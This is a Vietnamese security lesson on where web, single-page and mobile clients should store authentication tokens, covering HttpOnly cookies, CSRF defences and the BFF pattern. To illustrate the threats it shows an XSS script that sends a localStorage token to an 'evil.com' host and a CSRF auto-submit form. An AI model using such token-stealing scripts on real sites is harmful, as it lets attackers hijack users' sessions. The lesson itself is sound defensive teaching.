# Bài 32: Lưu token ở phía Client

> Chủ đề ⑤, cũng là chủ đề cuối trong lộ trình Authentication ([bài 17](17-authentication-topics-overview.md)). Khi client được server xác thực, nó **nhận một token** để dùng cho **authorization** mỗi khi gọi API hay truy cập hệ thống. **Câu hỏi:** client nên **lưu token ở đâu**? Những lựa chọn nào là **an toàn**?

Bài xét theo **3 loại client**:

```
   ① Web client (trình duyệt)   ② Single Page Application (SPA)   ③ Mobile application
```

---

## 1. Các nơi lưu trữ trên trình duyệt

| Nơi lưu | Ai tạo / ghi | JavaScript truy cập? | Tồn tại bao lâu |
|---|---|---|---|
| **Cookie** | **Server tạo**: gửi thông tin trong header `Set-Cookie`, trình duyệt lưu vào **cookie storage** | Có thể **chặn** bằng `HttpOnly` | Theo thời hạn cookie |
| **Local Storage** | **JavaScript** của trang ghi/đọc | ✅ **Luôn luôn** | **Vĩnh viễn** (tới khi bị xóa) |
| **Session Storage** | **JavaScript** của trang ghi/đọc | ✅ **Luôn luôn** | **Mất khi đóng phiên trình duyệt** |

- **Local storage** là **bộ nhớ lâu dài**. **Bất kỳ JavaScript nào** chạy trong trang của ta đều **tạo và đọc** được dữ liệu ở đây.
- **Session storage** **giống hệt local storage**, chỉ khác là **đóng phiên trình duyệt thì dữ liệu mất theo**.

---

## 2. ① Web client: lưu token trong **Cookie** ✅

### Vì sao cookie là nơi an toàn nhất trên trình duyệt?

> 🎯 **Mối đe dọa lớn nhất với token đến từ JavaScript.** Bảo vệ được token khỏi JavaScript là **bảo vệ được token**.

```
   Set-Cookie: access_token=eyJhbGci...; HttpOnly; Secure; SameSite=Lax
                                         ────────
                                            │
                    JavaScript (kể cả script độc hại) ──── X ────► không đọc được cookie
                    Trình duyệt ───── tự động gửi kèm request ───► Server ✅
```

- Cookie có thể khai báo **`HttpOnly`**, khi đó **JavaScript không truy cập được** cookie đó.
- Như vậy token được **bảo vệ khỏi JavaScript**.

### Điểm yếu: **CSRF**

- Cookie **dễ bị tấn công CSRF** (Cross-Site Request Forgery, xem [bài 01](01-security-concerns.md)).
- Nhưng có thể **ngăn chặn** nếu **thiết kế web application đúng cách**.

```
  CSRF: trang độc hại evil.com chứa
        <form action="https://shop.example.com/api/transfer" method="POST"> ... auto-submit
        → trình duyệt TỰ ĐỘNG gửi kèm cookie của shop.example.com → server tưởng là user thật
```

---

## 3. ❌ Không dùng Local Storage để lưu token

**Lý do 1:** local storage **truy cập được bằng JavaScript**.

**Lý do 2:** JavaScript có thể dẫn tới tấn công **Cross-Site Scripting (XSS)**:

```
  Kẻ tấn công chèn script vào trang (vd: qua ô bình luận không được lọc)
         │
         ▼
  <script>
     fetch("https://evil.com/steal?t=" + localStorage.getItem("access_token"))
  </script>
         │
         ▼
  MỌI user xem trang đó đều bị gửi token cho kẻ tấn công 💀
```

- XSS là kiểu tấn công **rất nguy hiểm**: khi xảy ra, nó có thể **xâm hại gần như mọi client** đang kết nối tới ứng dụng.
- **JavaScript là thủ phạm chính** của kiểu tấn công này.

> → **Không bao giờ** dùng browser local storage để lưu token.

---

## 4. ② Single Page Application (SPA): lưu token **trong bộ nhớ** (memory)

- SPA **theo định nghĩa** là ứng dụng **dựa trên JavaScript**.
- Nơi **duy nhất** SPA lưu được dữ liệu là **local storage**, mà local storage **không an toàn**.
- → Trên SPA **không có chỗ nào thật sự an toàn** để lưu token.

**Giải pháp của bài giảng:**

```
   SPA đăng nhập ──► nhận token ──► giữ trong BIẾN JavaScript (RAM)
                                     │
                                     ├─ dùng suốt phiên SPA
                                     └─ tải lại trang / đóng tab → token MẤT → đăng nhập lại
```

- Nhận token xong thì **giữ nó trong memory** (một biến trong JavaScript).
- **Dùng token đó chừng nào phiên SPA còn tồn tại.**

---

## 5. ③ Mobile application: dùng kho bí mật của nền tảng

Các nền tảng di động cung cấp **vùng lưu trữ riêng tư** để giữ **dữ liệu bí mật** an toàn.

| Nền tảng | Nơi lưu | Dùng cho |
|---|---|---|
| **iOS** | **Keychain** | Password, **token**, thông tin bí mật khác |
| **Android** | **Keystore** | Lưu an toàn **dữ liệu riêng của ứng dụng** |

---

## 6. Tổng kết

| Loại client | ✅ Nơi lưu token | ❌ Tránh |
|---|---|---|
| **Web client** | **Cookie** (`HttpOnly`) + thiết kế chống CSRF | Local storage, session storage |
| **SPA** | **Memory** (biến JS, sống theo phiên SPA) | Local storage |
| **Mobile (iOS)** | **Keychain** | File thường, SharedPreferences/UserDefaults dạng rõ |
| **Mobile (Android)** | **Keystore** | như trên |

> ⚠️ **Điều cần nhớ:** browser local storage là nơi **rất tiện** để lưu token, nhưng **rất không an toàn**. **Không** dùng nó cho web client.

---

> **📝 Bổ sung, ngoài bài giảng: cấu hình cookie đúng chuẩn**
> ```http
> Set-Cookie: __Host-session=abc123; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=3600
> ```
> | Thuộc tính | Tác dụng |
> |---|---|
> | `HttpOnly` | JavaScript **không đọc được**, chống đánh cắp qua XSS |
> | `Secure` | Chỉ gửi qua **HTTPS** |
> | `SameSite=Lax` / `Strict` | **Không gửi cookie** trong request **khởi tạo từ site khác**. Đây là lớp chống **CSRF** chính. Chrome mặc định `Lax` nếu không khai báo |
> | Tiền tố `__Host-` | Bắt buộc `Secure`, `Path=/`, **không có `Domain`**, nên subdomain khác không ghi đè được |
> | `Max-Age` / `Expires` | Thời hạn. Nên ngắn |
>
> **Cách chống CSRF ("thiết kế web app đúng cách"):**
> - `SameSite`.
> - **CSRF token** (synchronizer token hoặc double-submit cookie) cho mọi request thay đổi dữ liệu.
> - Kiểm tra header `Origin`/`Referer`.
> - **Không** dùng GET để thay đổi dữ liệu.
>
> Lưu ý: cookie giới hạn **~4 KB**. JWT có nhiều claim có thể vượt ngưỡng này. Đây là một lý do nên lưu **session ID nhỏ** trong cookie thay vì cả JWT.

> **📝 Bổ sung, ngoài bài giảng: `HttpOnly` không phải "thuốc chữa XSS"**
> - `HttpOnly` ngăn **đánh cắp** token, nhưng **không ngăn lạm dụng**. Script độc hại vẫn **gửi request từ chính trình duyệt nạn nhân**, cookie **tự động đi kèm**, nên vẫn thao tác được thay user khi trang đang mở.
> - Token **trong memory** của SPA **cũng không miễn nhiễm XSS**: script độc hại chạy cùng trang có thể chặn `fetch`, đọc biến hoặc móc vào luồng đăng nhập. Memory chỉ **giảm** rủi ro, vì token không còn sau khi đóng tab và không bị đọc hàng loạt từ storage.
> - **Phòng XSS từ gốc** mới là chính:
>   - **escape/encode output**;
>   - framework tự escape (React, Angular);
>   - **Content Security Policy (CSP)**;
>   - không dùng `innerHTML`/`eval` với dữ liệu người dùng;
>   - kiểm soát thư viện bên thứ ba.

> **📝 Bổ sung, ngoài bài giảng: SPA ngày nay. Mẫu BFF được khuyến nghị**
>
> Giữ token trong memory có nhược điểm: **F5 là mất**, và refresh token cũng không có chỗ an toàn để giữ. Cách làm "silent refresh" bằng iframe ẩn **đã hỏng** vì trình duyệt chặn **third-party cookie**. Tài liệu IETF **"OAuth 2.0 for Browser-Based Applications"** khuyến nghị theo thứ tự:
>
> | Mẫu | Mô tả | Mức an toàn |
> |---|---|---|
> | **1. BFF (Backend for Frontend)** | Một backend nhỏ, cùng domain với SPA, làm **OAuth client** (Auth Code + PKCE), **giữ token phía server**. SPA chỉ có **session cookie HttpOnly** và gọi API **qua BFF** | ⭐ **Cao nhất**. Token **không bao giờ** xuống trình duyệt |
> | **2. Token-Mediating Backend** | Backend lấy token rồi đưa access token cho SPA (giữ trong memory). Refresh token ở lại backend | Trung bình |
> | **3. Browser-based OAuth client** | SPA tự làm OAuth (Auth Code + PKCE), token trong memory, refresh token **xoay vòng (rotation)** và ngắn hạn | Thấp nhất trong ba. Chỉ dùng khi không thể có backend |
>
> ```
>   SPA ──cookie HttpOnly (session)──► BFF (cùng domain) ──Bearer token──► Gateway / APIs
>                                        │ giữ access + refresh token
>                                        └── Auth Code + PKCE ──► Auth Server
> ```
> Đây chính là mô hình đã gợi ý ở [bài 20](20-stateful-authentication.md) và [bài 29](29-oauth2-flow-choice-for-system.md): **trình duyệt dùng stateful session, phía sau dùng stateless token**.

> **📝 Bổ sung, ngoài bài giảng: mobile app làm đúng cách**
> - **Android Keystore** chủ yếu giữ **khóa mật mã** (có thể nằm trong chip bảo mật TEE/StrongBox), **không phải** kho dữ liệu tùy ý. Cách làm phổ biến là **mã hóa token bằng khóa trong Keystore** rồi mới lưu.
> - iOS Keychain nên dùng mức truy cập như `kSecAttrAccessibleWhenUnlockedThisDeviceOnly`, để token **không bị sao lưu sang thiết bị khác**.
> - Có thể yêu cầu **sinh trắc học** (Face ID, vân tay) trước khi dùng refresh token.
> - **Đăng nhập trên mobile** nên dùng **Auth Code + PKCE qua trình duyệt hệ thống** (ASWebAuthenticationSession, Custom Tabs), **không** dùng WebView nhúng tự vẽ form (RFC 8252, thư viện **AppAuth**).
> - **Không** lưu token trong SharedPreferences hay UserDefaults dạng rõ, file log, hoặc bộ nhớ ngoài.

---

## 💡 Ý chính

> - **Trình duyệt có 3 nơi lưu:**
>   - **Cookie**: server tạo, có thể đặt **`HttpOnly`** để chặn JavaScript;
>   - **Local storage**: lâu dài, JavaScript truy cập được;
>   - **Session storage**: như local storage nhưng mất khi đóng phiên.
> - **Mối đe dọa lớn nhất với token là JavaScript (XSS).** Bảo vệ token khỏi JS là bảo vệ được token.
> - **Web client:** lưu trong **cookie `HttpOnly`**, nơi an toàn nhất trên trình duyệt. Cookie dễ bị **CSRF**, nhưng **chặn được** nếu thiết kế đúng.
> - **Không bao giờ** dùng **local storage**: JS đọc được, và **XSS** có thể xâm hại mọi client.
> - **SPA:** không có chỗ an toàn để lưu, nên **giữ token trong memory** suốt phiên SPA.
> - **Mobile:** **Keychain** (iOS), **Keystore** (Android).
> - ⭐ *Ngoài bài giảng:* SPA hiện đại nên dùng mẫu **BFF**: token ở backend, trình duyệt chỉ giữ cookie `HttpOnly`.

---

### Ghi chú sửa lỗi transcript

| Transcript | Sửa thành | Ghi chú |
|---|---|---|
| "So web clients **there** run on a browser" | web clients **they** run on a browser | Nghe nhầm |
| "called **less** local storage" | called **local storage** | Thừa từ |
| "**Java Scripts**" (nhiều lần) | **JavaScript** | Viết sai tên ngôn ngữ |
| "the biggest vulnerability to tokens **come** from JavaScript" | **comes** from JavaScript | Sai ngữ pháp |
| "it pretty much compromises **the every** client" | compromises **every** client | Thừa mạo từ. Về nội dung, XSS ảnh hưởng mọi user **truy cập trang bị chèn script**, không phải mọi client của hệ thống |
| "as long as the single page application session **last**" | session **lasts** | Sai ngữ pháp |
| "**key chains**" / "**key store**" | **Keychain** (iOS) / **Keystore** (Android) | Tên riêng của nền tảng |
| "We should use browser cookies, single page applications. We should rely on memory." | **For web clients** we should use browser cookies; **for single page applications** we should rely on memory | Ngắt câu sai |
| "they can be they are accessible through Java Scripts" | they are accessible through JavaScript | Nói vấp |
